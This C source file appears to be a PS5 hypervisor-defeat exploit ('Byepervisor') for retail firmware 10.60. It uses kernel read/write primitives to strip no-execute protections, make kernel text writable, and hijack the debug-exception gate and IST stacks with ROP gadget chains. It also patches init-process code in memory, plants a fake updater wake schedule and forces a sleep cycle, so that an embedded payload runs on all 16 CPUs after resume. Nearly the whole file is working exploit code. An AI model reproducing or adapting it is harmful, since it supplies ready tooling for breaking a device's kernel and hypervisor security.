// 10.60 GameOS-return carrier. Layout and 16-CPU IST fallbacks follow
// ps5-linux-loader/source/hv_defeat_1160.c (GPL-3.0); no Linux takeover hooks.
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <pthread.h>
#include <unistd.h>
#include <sys/syscall.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <time.h>
#include <ps5/kernel.h>
#include "kdlsym.h"
#include "khook.h"
#include "paging.h"
#include "util.h"
extern unsigned char break_hv[];
extern unsigned int break_hv_len;
extern int send_1060_result(const char *result);
int sceSystemStateMgrEnterStandby(void);

#define MINI_SYSCORE_REPEAT_CHECK_VA 0x401915ULL
#define MINI_SYSCORE_REPEAT_BRANCH_OFFSET 12U
#define EAP_WAKE_DELAY_SECONDS 60
#define EAP_UPDATER_DIR "/system_data/eap/rodata/updater"
#define EAP_WAKE_PATH EAP_UPDATER_DIR "/best_update_times.json"
#define EAP_WAKE_TEMP EAP_UPDATER_DIR "/best_update_times.json.byepervisor-new"
#define EAP_WAKE_BACKUP EAP_UPDATER_DIR "/best_update_times.json.byepervisor-backup"

#define NCPU 16
#define AP_PA 0x3ffff000ULL
#define CAVE_ORACLE 0x440ULL
#define CAVE_FALLBACK 0x1400ULL
#define CAVE_SOURCE 0x2800ULL
#define CAVE_SAVE 0x3000ULL
#define CAVE_STASH 0x3400ULL
#define CAVE_STATE 0x3000ULL
#define STATE_ARMED 0x493950524f444152ULL
#define AP_MODE 0x313631312d504142ULL
#define MARK_ENTERED 0x454e544552454431ULL
#define MARK_STRIKE 0x31454b4952545356ULL
#define MARK_DONE 0x444f4e452d415031ULL
#define CHAIN_MARK 0x434841494e2d3031ULL
#define TSS_SLOT(base, cpu) ((base) + (uint64_t)(cpu) * 0x68 + 0x4c)

static char g_arm_report[256];

static void *send_arm_report_thread(void *unused)
{
  (void)unused;
  if (send_1060_result(g_arm_report) != 0)
    printf("10.60 arm result listener was not collected before suspend\n");
  return NULL;
}

static void send_arm_report_async(const char *report)
{
  pthread_t thread;

  snprintf(g_arm_report, sizeof(g_arm_report), "%s", report);
  if (pthread_create(&thread, NULL, send_arm_report_thread, NULL) == 0)
    pthread_detach(thread);
  else
    printf("10.60 could not start async arm-report thread\n");
}

struct eap_wake_schedule {
  int installed;
  int had_original;
};

static int sync_eap_updater_dir(void)
{
  int saved_errno;
  int fd = open(EAP_UPDATER_DIR, O_RDONLY | O_DIRECTORY);

  if (fd < 0)
    return -errno;
  if (fsync(fd) != 0) {
    saved_errno = errno;
    close(fd);
    return -saved_errno;
  }
  if (close(fd) != 0)
    return -errno;
  return 0;
}

static int write_all(int fd, const char *data, size_t size)
{
  size_t done = 0;

  while (done != size) {
    ssize_t written = write(fd, data + done, size - done);

    if (written < 0) {
      if (errno == EINTR)
        continue;
      return -errno;
    }
    if (written == 0)
      return -EIO;
    done += (size_t)written;
  }
  return 0;
}

static int restore_eap_wake_schedule(struct eap_wake_schedule *schedule)
{
  int result;

  if (!schedule->installed && !schedule->had_original)
    return 0;
  if (schedule->installed &&
      unlink(EAP_WAKE_PATH) != 0 && errno != ENOENT)
    return -errno;
  schedule->installed = 0;
  if (schedule->had_original &&
      rename(EAP_WAKE_BACKUP, EAP_WAKE_PATH) != 0)
    return -errno;
  schedule->had_original = 0;
  result = sync_eap_updater_dir();
  return result;
}

static int install_eap_wake_schedule(struct eap_wake_schedule *schedule,
                                     char *timestamp, size_t timestamp_size)
{
  char json[96];
  struct stat st;
  struct tm utc;
  time_t wake_time;
  int fd = -1;
  int result;
  int json_size;

  memset(schedule, 0, sizeof(*schedule));
  if (stat(EAP_WAKE_BACKUP, &st) == 0) {
    // Recover an official schedule left behind if a prior payload did not
    // survive resume.
    if (unlink(EAP_WAKE_PATH) != 0 && errno != ENOENT)
      return -errno;
    if (rename(EAP_WAKE_BACKUP, EAP_WAKE_PATH) != 0)
      return -errno;
  } else if (errno != ENOENT) {
    return -errno;
  }
  if (unlink(EAP_WAKE_TEMP) != 0 && errno != ENOENT)
    return -errno;

  wake_time = time(NULL);
  if (wake_time <= 0 || wake_time > (time_t)(INT64_MAX - EAP_WAKE_DELAY_SECONDS))
    return -ERANGE;
  wake_time += EAP_WAKE_DELAY_SECONDS;
  if (gmtime_r(&wake_time, &utc) == NULL ||
      strftime(timestamp, timestamp_size, "%Y-%m-%dT%H:%M:%SZ", &utc) == 0)
    return -EINVAL;
  json_size = snprintf(json, sizeof(json),
                       "{\"timeList\":[\"%s\"]}\n", timestamp);
  if (json_size < 0 || (size_t)json_size >= sizeof(json))
    return -EOVERFLOW;

  if (stat(EAP_WAKE_PATH, &st) == 0) {
    if (rename(EAP_WAKE_PATH, EAP_WAKE_BACKUP) != 0)
      return -errno;
    schedule->had_original = 1;
  } else if (errno != ENOENT) {
    return -errno;
  }

  fd = open(EAP_WAKE_TEMP, O_WRONLY | O_CREAT | O_EXCL | O_SYNC, 0644);
  if (fd < 0) {
    result = -errno;
    goto fail;
  }
  result = write_all(fd, json, (size_t)json_size);
  if (result == 0 && fsync(fd) != 0)
    result = -errno;
  if (close(fd) != 0 && result == 0)
    result = -errno;
  fd = -1;
  if (result != 0)
    goto fail;
  if (rename(EAP_WAKE_TEMP, EAP_WAKE_PATH) != 0) {
    result = -errno;
    goto fail;
  }
  schedule->installed = 1;
  result = sync_eap_updater_dir();
  if (result == 0)
    return 0;

fail:
  if (fd >= 0)
    close(fd);
  unlink(EAP_WAKE_TEMP);
  restore_eap_wake_schedule(schedule);
  return result;
}



static int readq(uint64_t va, uint64_t *out);

static int process_va_to_pa(uint64_t proc, uint64_t va, uint64_t *pa)
{
  static const int shifts[] = { 39, 30, 21, 12 };
  uint64_t vmspace, pmap, table, entry;

  if (!proc || readq(proc + KERNEL_OFFSET_PROC_P_VMSPACE, &vmspace) ||
      !vmspace || readq(vmspace + KERNEL_OFFSET_VMSPACE_VM_PMAP, &pmap) ||
      !pmap || readq(pmap + KERNEL_OFFSET_PMAP_PM_PML4, &table) || !table)
    return -1;

  for (int level = 0; level < 4; ++level) {
    uint64_t entry_addr = table + (((va >> shifts[level]) & 0x1ff) * 8);

    if (readq(entry_addr, &entry) || !(entry & 1))
      return -1;
    if (level == 1 && (entry & 0x80)) {
      *pa = (entry & 0x000fffffc0000000ULL) | (va & 0x3fffffff);
      return 0;
    }
    if (level == 2 && (entry & 0x80)) {
      *pa = (entry & 0x000fffffffe00000ULL) | (va & 0x1fffff);
      return 0;
    }
    if (level == 3) {
      *pa = (entry & 0x000ffffffffff000ULL) | (va & 0xfff);
      return 0;
    }
    table = kdldmap(entry & 0x000ffffffffff000ULL);
    if (!table)
      return -1;
  }
  return -1;
}

static int patch_mini_syscore_repeat_suspend(uint64_t *patch_pa)
{
  static const uint8_t signature[] = {
      0xbf, 0x3e, 0x00, 0x00, 0x00, 0xe8, 0xa1,
      0x59, 0x02, 0x00, 0x85, 0xc0, 0x74, 0x11,
  };
  uint64_t proc = kernel_get_proc(1);
  uint64_t pa;
  uint8_t actual[sizeof(signature)];
  uint8_t branch = 0xeb, verify = 0;

  *patch_pa = 0;
  if (!proc) {
    printf("10.60 auto-wake: PID 1 proc unavailable\n");
    return -1;
  }
  if (process_va_to_pa(proc, MINI_SYSCORE_REPEAT_CHECK_VA, &pa) != 0) {
    printf("10.60 auto-wake: PID 1 mini-syscore VA translation failed\n");
    return -2;
  }
  if (kernel_copyout(kdldmap(pa), actual, sizeof(actual)) != 0) {
    printf("10.60 auto-wake: PID 1 mini-syscore signature read failed\n");
    return -3;
  }
  if (memcmp(actual, signature, sizeof(signature)) != 0) {
    printf("10.60 auto-wake: PID 1 signature mismatch: "
           "%02x%02x%02x%02x %02x%02x%02x%02x "
           "%02x%02x%02x%02x%02x%02x\n",
           actual[0], actual[1], actual[2], actual[3],
           actual[4], actual[5], actual[6], actual[7],
           actual[8], actual[9], actual[10], actual[11],
           actual[12], actual[13]);
    return -4;
  }

  pa += MINI_SYSCORE_REPEAT_BRANCH_OFFSET;
  if (kernel_copyin(&branch, kdldmap(pa), sizeof(branch)) != 0 ||
      kernel_copyout(kdldmap(pa), &verify, sizeof(verify)) != 0 ||
      verify != branch)
    return -5;

  *patch_pa = pa;
  printf("10.60 auto-wake: patched mini-syscore PID 1 branch=%lx\n", pa);
  return 0;
}

static int restore_mini_syscore_repeat_suspend(uint64_t patch_pa)
{
  uint8_t current = 0, branch = 0x74, verify = 0;
  uint64_t va;

  if (!patch_pa)
    return -1;
  va = kdldmap(patch_pa);
  if (!va || kernel_copyout(va, &current, sizeof(current)) != 0 ||
      current != 0xeb ||
      kernel_copyin(&branch, va, sizeof(branch)) != 0 ||
      kernel_copyout(va, &verify, sizeof(verify)) != 0 ||
      verify != branch)
    return -1;
  printf("10.60 auto-wake: restored mini-syscore repeat branch\n");
  return 0;
}


static int readk(uint64_t va, void *out, size_t len)
{
  return kernel_copyout(va, out, len);
}
static int writek(uint64_t va, const void *in, size_t len)
{
  return kernel_copyin(in, va, len);
}
static int readq(uint64_t va, uint64_t *out)
{
  return readk(va, out, sizeof(*out));
}
static int writeq(uint64_t va, uint64_t value)
{
  return writek(va, &value, sizeof(value));
}
static int checked_write(uint64_t va, const void *data, size_t len)
{
  uint8_t verify[0x400];
  if (len > sizeof(verify) || writek(va, data, len) ||
      readk(va, verify, len))
    return -1;
  return memcmp(verify, data, len) ? -1 : 0;
}
static int checked_q(uint64_t va, uint64_t value)
{
  uint64_t actual;
  return writeq(va, value) || readq(va, &actual) || actual != value ? -1 : 0;
}


// Walk the live kernel CR3 directly: the SDK's 13.x recursive-map globals
// are not supplied by the 10.60 offset table.
static int make_ap_executable(uint64_t cr3, uint64_t dmap)
{
  uint64_t table = cr3;
  const uint64_t va = dmap + AP_PA;
  for (int level = 0; level < 4; ++level) {
    uint64_t entry, addr = dmap + (table & 0x000ffffffffff000ULL) +
                           (((va >> (39 - level * 9)) & 0x1ff) * 8);
    if (readq(addr, &entry) || !(entry & 1))
      return -1;
    if (entry & (1ULL << 63)) {
      entry &= ~(1ULL << 63);
      if (checked_q(addr, entry))
        return -1;
    }
    if ((level == 1 || level == 2) && (entry & 0x80))
      return 0;
    if (level == 3)
      return 0;
    table = entry;
  }
  return -1;
}

static int enable_kernel_text_writes(uint64_t cr3, uint64_t dmap)
{
  const uint64_t end = KERNEL_ADDRESS_DATA_BASE;
  uint64_t va = ktext(0);

  if (!va || end <= va)
    return -1;

  while (va < end) {
    uint64_t entry, table = cr3;

    // Resolve the PML4E and PDPTE, then retain the PDE address so one walk
    // covers every 4 KiB page in this 2 MiB region.
    for (int level = 0; level < 2; ++level) {
      uint64_t entry_addr =
          dmap + (table & 0x000ffffffffff000ULL) +
          (((va >> (39 - level * 9)) & 0x1ff) * 8);
      if (readq(entry_addr, &entry) || !(entry & 1) ||
          (level == 1 && (entry & 0x80)))
        return -1;
      table = entry;
    }

    uint64_t pde_addr =
        dmap + (table & 0x000ffffffffff000ULL) +
        (((va >> 21) & 0x1ff) * 8);
    uint64_t pde;
    if (readq(pde_addr, &pde) || !(pde & 1))
      return -1;

    uint64_t writable_pde = pde;
    CLEAR_PDE_BIT(writable_pde, XOTEXT);
    SET_PDE_BIT(writable_pde, RW);
    if (writable_pde != pde && checked_q(pde_addr, writable_pde))
      return -1;

    uint64_t region_end = (va + 0x200000) & ~0x1fffffULL;
    if (region_end > end)
      region_end = end;
    if (pde & 0x80) {
      va = region_end;
      continue;
    }

    uint64_t pt = pde & 0x000ffffffffff000ULL;
    while (va < region_end) {
      uint64_t pte_addr = dmap + pt + (((va >> 12) & 0x1ff) * 8);
      uint64_t pte;
      if (readq(pte_addr, &pte) || !(pte & 1))
        return -1;
      uint64_t writable_pte = pte;
      CLEAR_PDE_BIT(writable_pte, XOTEXT);
      SET_PDE_BIT(writable_pte, RW);
      if (writable_pte != pte && checked_q(pte_addr, writable_pte))
        return -1;
      va += 0x1000;
    }
  }
  return 0;
}


static int restore_ists(uint64_t tss, const uint64_t saved[NCPU])
{
  int failed = 0;
  for (int i = 0; i < NCPU; ++i)
    failed |= writeq(TSS_SLOT(tss, i), saved[i]) != 0;
  for (int i = 0; i < NCPU; ++i) {
    uint64_t actual;
    failed |= readq(TSS_SLOT(tss, i), &actual) != 0 || actual != saved[i];
  }
  return failed ? -1 : 0;
}

static int validate_tss(uint64_t tss, int db_ist, uint64_t saved[NCPU])
{
  uint64_t rsp[NCPU], db_stack[NCPU];
  for (int cpu = 0; cpu < NCPU; ++cpu) {
    uint64_t base = tss + (uint64_t)cpu * 0x68;
    if (readq(base + 4, &rsp[cpu]) ||
        readq(base + 0x24 + (db_ist - 1) * 8, &db_stack[cpu]) ||
        readq(TSS_SLOT(tss, cpu), &saved[cpu]) ||
        (rsp[cpu] >> 47) != 0x1ffff || !db_stack[cpu] || saved[cpu])
      return -1;
    for (int prior = 0; prior < cpu; ++prior)
      if (rsp[cpu] == rsp[prior] || db_stack[cpu] == db_stack[prior])
        return -1;
  }
  return 0;
}

static int stage_fallbacks(uint64_t cave)
{
  for (int cpu = 1; cpu < NCPU; ++cpu) {
    uint64_t va = cave + CAVE_FALLBACK + (uint64_t)(cpu - 1) * 0x100;
    uint8_t chain[0x100] = {0};
    uint64_t iret = kgadget(KERNEL_GADGET_IRETQ);
    uint64_t pop_rsp = kgadget(KERNEL_GADGET_POP_RSP);
    uint64_t trampoline = va + 0x20;
    memcpy(chain + 0x20, &iret, 8);
    memcpy(chain + 0x50, &pop_rsp, 8);
    memcpy(chain + 0x58, &trampoline, 8);
    if (checked_write(va, chain, sizeof(chain)))
      return -1;
  }
  return 0;
}

static int check_results(uint64_t cave, uint64_t tss,
                         const uint64_t saved[NCPU], uint64_t gate_lo,
                         uint64_t gate_hi)
{
  uint64_t result[8], detail[7], gate[2];
  if (readk(cave + CAVE_ORACLE, result, sizeof(result)))
    return -1;
  if (result[3] != MARK_DONE)
    return 0; // not yet resumed / AP still executing
  if (readk(cave + CAVE_STASH, detail, sizeof(detail)) ||
      readk(kdlsym(KERNEL_SYM_IDT_ARRAY) + 16, gate, sizeof(gate)))
    return -1;
  // A failed AP scan still requires IST cleanup. Never restore until the
  // original #DB gate is back, otherwise ordinary debug traps may fault.
  if (gate[0] != gate_lo || gate[1] != gate_hi)
    return -2;
  int cleanup_error = restore_ists(tss, saved);
  if (!cleanup_error)
    cleanup_error = checked_q(cave + CAVE_STATE, 0);
  if (cleanup_error)
    return -3;
  if (result[0] != MARK_ENTERED || result[1] != MARK_STRIKE ||
      result[5] || result[6] != NCPU || result[7] != NCPU ||
      detail[0] || detail[2] != 1 || detail[3] != NCPU ||
      detail[5] != NCPU || detail[6] != NCPU) {
    printf("10.60 AP failed: error=%lu self=%lu targets=%lu written=%lu verified=%lu\n",
           detail[0], detail[2], detail[3], detail[5], detail[6]);
    return -4;
  }
  printf("10.60 AP verified: 16/16 VMCBs; all IST6 slots restored\n");
  notifyf("Byepervisor 10.60: 16/16 VMCBs; all IST6 slots restored");
  return 1;
}

int hv1060_run(void)
{
  uint64_t proc, vmspace, pmap, pml4, cr3, dmap, gate[2], saved[NCPU];
  uint64_t cave = kdlsym(KERNEL_SYM_DATA_CAVE);
  uint64_t tss = kdlsym(KERNEL_SYM_COMMON_TSS);
  uint64_t idt = kdlsym(KERNEL_SYM_IDT_ARRAY);
  uint64_t oracle = cave + CAVE_ORACLE;
  uint64_t state;
  khook_t hook;
  kh_chain_t chain;
  uint8_t chain_buf[0x800], source[0x800] = {0};
  uint64_t armed_gate, armed_ist, expected_gate, pivot;
  uint64_t mini_patch_pa = 0;
  struct eap_wake_schedule wake_schedule = {0};
  char arm_report[256], wake_timestamp[32];
  int mini_patch_rc = -1;
  int wake_schedule_rc = -1;
  int db_ist, r, rollback_error;

  if (kernel_get_fw_version() != 0x10600006 ||
      sceKernelGetMainSocId() != 0x840f80 ||
      !cave || !tss || !idt || break_hv_len == 0 ||
      break_hv_len > sizeof(source))
    return -1; // regular retail 10.60 only
  proc = kernel_get_proc(0);
  if (!proc || readq(proc + KERNEL_OFFSET_PROC_P_VMSPACE, &vmspace) ||
      !vmspace || readq(vmspace + 0x1d8, &pmap) || !pmap ||
      readq(pmap + 0x20, &pml4) || readq(pmap + 0x28, &cr3) ||
      !pml4 || !cr3 || (pml4 >> 48) != 0xffff || (cr3 & 0xfff) ||
      cr3 >= 0x1000000000ULL || ((pml4 - cr3) & 0x3fff))
    return -2;
  dmap = pml4 - cr3;
  kdset_dmap_1060(dmap);
  // Mirror the original 13.x carrier's prerequisite for CPU affinity.
  if (kernel_set_ucred_authid(getpid(), 0x4800000000000007ULL))
    return -3;
  if (pin_to_core(0) || get_cpu_core() != 15 ||
      readk(idt + 16, gate, sizeof(gate)) ||
      !(gate[0] & (1ULL << 47)))
    return -3;
  if (readq(cave + CAVE_STATE, &state))
    return -4;
  if (state == STATE_ARMED) {
    // On restart, the gate and IST6 slots may still be hooked. Recover the
    // original values from the verified persistent save block.
    if (readq(cave + CAVE_SAVE + 8, &gate[0]) ||
        readq(cave + CAVE_SAVE + 16, &gate[1]) ||
        readk(cave + CAVE_SAVE + 0x18, saved, sizeof(saved)))
      return -4;
    for (;;) {
      r = check_results(cave, tss, saved, gate[0], gate[1]);
      if (r) return r == 1 ? 0 : r;
      sceKernelSleep(1);
    }
  }
  if (state != 0)
    return -5;
  db_ist = (gate[0] >> 32) & 7;
  // The pivot changes only the gate's low qword. Reject a descriptor whose
  // high half would differ before mutating any kernel state.
  if (db_ist < 1 ||
      gate[1] != (kgadget(KERNEL_GADGET_PIVOT_ADD_RSP28_RET) >> 32) ||
      validate_tss(tss, db_ist, saved))
    return -4;
  if (make_ap_executable(cr3, dmap))
    return -6;
  if (enable_kernel_text_writes(cr3, dmap))
    return -17;
  printf("10.60 kernel text is readable and writable after resume\n");
  memcpy(source, break_hv, break_hv_len);
  if (checked_write(cave + CAVE_SOURCE, source, 0x400) ||
      checked_write(cave + CAVE_SOURCE + 0x400, source + 0x400, 0x400) ||
      stage_fallbacks(cave))
    return -7;
  if (checked_q(oracle, 0) || checked_q(oracle + 0x08, 0) ||
      checked_q(oracle + 0x18, 0) || checked_q(oracle + 0x20, 0))
    return -8;
  for (int i = 0; i < 7; ++i)
    if (checked_q(cave + CAVE_STASH + (uint64_t)i * 8, 0))
      return -8;
  if (kh_init(&hook, readk, writek, ktext(0), cave, 6))
    return -9;
  hook.tss_stride = 0x68;
  hook.oneshot = 1;
  kh_set_tables(&hook, idt, tss);
  kh_set_core(&hook, 0);
  kh_set_hook_target(&hook, kdlsym(KERNEL_SYM_HV_MP_STARTUP_CALL));
  kh_set_resume_rsi(&hook, dmap + AP_PA);
  kh_set_resume_rdx(&hook, cr3);
  kh_chain_init(&chain, chain_buf, sizeof(chain_buf));
  kh_chain_store(&chain, idt + 16, gate[0]);
  kh_chain_store(&chain, oracle + 0x20, CHAIN_MARK);
  kh_chain_memcpy(&chain, dmap + AP_PA, cave + CAVE_SOURCE, 0x800);
  kh_chain_store(&chain, dmap + AP_PA + 0xf00,
                 kdlsym(KERNEL_SYM_MP_STARTUP_INIT_VECTOR));
  kh_chain_store(&chain, dmap + AP_PA + 0xf08, dmap);
  kh_chain_store(&chain, dmap + AP_PA + 0xf10, oracle);
  kh_chain_store(&chain, dmap + AP_PA + 0xf18, 0); // regular retail HV offset
  kh_chain_store(&chain, dmap + AP_PA + 0xf20, cave + CAVE_STASH);
  kh_chain_store(&chain, dmap + AP_PA + 0xf28, dmap + AP_PA);
  kh_chain_store(&chain, dmap + AP_PA + 0xf30, cr3);
  kh_chain_store(&chain, dmap + AP_PA + 0xf38, AP_MODE);
  if (chain.err || checked_q(cave + CAVE_SAVE + 8, gate[0]) ||
      checked_q(cave + CAVE_SAVE + 16, gate[1]))
    return -10;
  for (int i = 0; i < NCPU; ++i)
    if (checked_q(cave + CAVE_SAVE + 0x18 + (uint64_t)i * 8, saved[i]))
      return -10;
  if (checked_q(cave + CAVE_STATE, STATE_ARMED))
    return -10;
  for (int cpu = 1; cpu < NCPU; ++cpu)
    if (checked_q(TSS_SLOT(tss, cpu),
                  cave + CAVE_FALLBACK + (uint64_t)(cpu - 1) * 0x100 + 0x50)) {
      r = -11;
      goto rollback;
    }
  mini_patch_rc = patch_mini_syscore_repeat_suspend(&mini_patch_pa);
  if (mini_patch_rc != 0) {
    r = -18;
    goto rollback;
  }
  r = kh_install(&hook, &chain);
  if (r) {
    r = -12;
    goto rollback;
  }
  kh_trigger(&hook);
  pivot = kgadget(KERNEL_GADGET_PIVOT_ADD_RSP28_RET);
  expected_gate = (pivot & 0xffff) | (gate[0] & 0xffff0000ULL) |
                  (6ULL << 32) | (0x8eULL << 40) |
                  (((pivot >> 16) & 0xffff) << 48);
  if (readq(idt + 16, &armed_gate) ||
      readq(TSS_SLOT(tss, 0), &armed_ist) ||
      readq(cave + CAVE_STATE, &state)) {
    notifyf("10.60 hook state unreadable; cold reboot required");
    return -14;
  }
  if (armed_gate != expected_gate || armed_ist != cave + 0x240 ||
      state != STATE_ARMED) {
    // With the original gate restored, #DB no longer uses IST6.
    if (armed_gate != gate[0] || restore_ists(tss, saved) ||
        checked_q(cave + CAVE_STATE, 0)) {
      notifyf("10.60 gate/IST mismatch; cold reboot required");
      return -15;
    }
    return -16;
  }
  wake_schedule_rc = install_eap_wake_schedule(
      &wake_schedule, wake_timestamp, sizeof(wake_timestamp));
  if (wake_schedule_rc != 0) {
    notifyf("10.60 EAP wake setup failed (%d); rolling back hook",
            wake_schedule_rc);
    r = -19;
    goto rollback;
  }
  snprintf(arm_report, sizeof(arm_report),
           "BYEPERVISOR_1060_ARMED gate=%016lx ist6=%016lx state=%016lx mini=%x wake=%s\n",
           armed_gate, armed_ist, state, mini_patch_rc, wake_timestamp);
  printf("%s", arm_report);
  send_arm_report_async(arm_report);
  notifyf("Byepervisor 10.60 armed; rest in 3 seconds, EAP wake at %s",
          wake_timestamp);

  sleep(3);
  r = sceSystemStateMgrEnterStandby();
  if (r != 0) {
    restore_eap_wake_schedule(&wake_schedule);
    notifyf("10.60 automatic rest request failed (0x%x); rolling back hook", r);
    goto rollback;
  }
  // EnterStandby queues the transition and returns before physical suspend.
  // Keep the EAP schedule installed until the AP resume marker proves that
  // the console has actually completed a sleep/wake cycle.
  for (;;) {
    r = check_results(cave, tss, saved, gate[0], gate[1]);
    if (r) {
      wake_schedule_rc = restore_eap_wake_schedule(&wake_schedule);
      if (wake_schedule_rc != 0)
        notifyf("10.60 resumed; EAP wake schedule restore failed (%d)",
                wake_schedule_rc);
      if (r == 1)
        return wake_schedule_rc == 0 ? 0 : -20;
      return r;
    }
    sceKernelSleep(1);
  }
rollback:
  // kh_install may have changed either half of the gate before reporting
  // failure. Restore the original gate *before* clearing fallback ISTs.
  rollback_error = checked_q(idt + 24, gate[1]);
  rollback_error |= checked_q(idt + 16, gate[0]);
  rollback_error |= restore_ists(tss, saved);
  rollback_error |= checked_q(cave + CAVE_STATE, 0);
  if (wake_schedule.installed || wake_schedule.had_original)
    rollback_error |= restore_eap_wake_schedule(&wake_schedule);
  if (mini_patch_pa)
    rollback_error |= restore_mini_syscore_repeat_suspend(mini_patch_pa);
  if (rollback_error) {
    notifyf("10.60 hook rollback failed; cold reboot required");
    return -13;
  }
  return r;
}
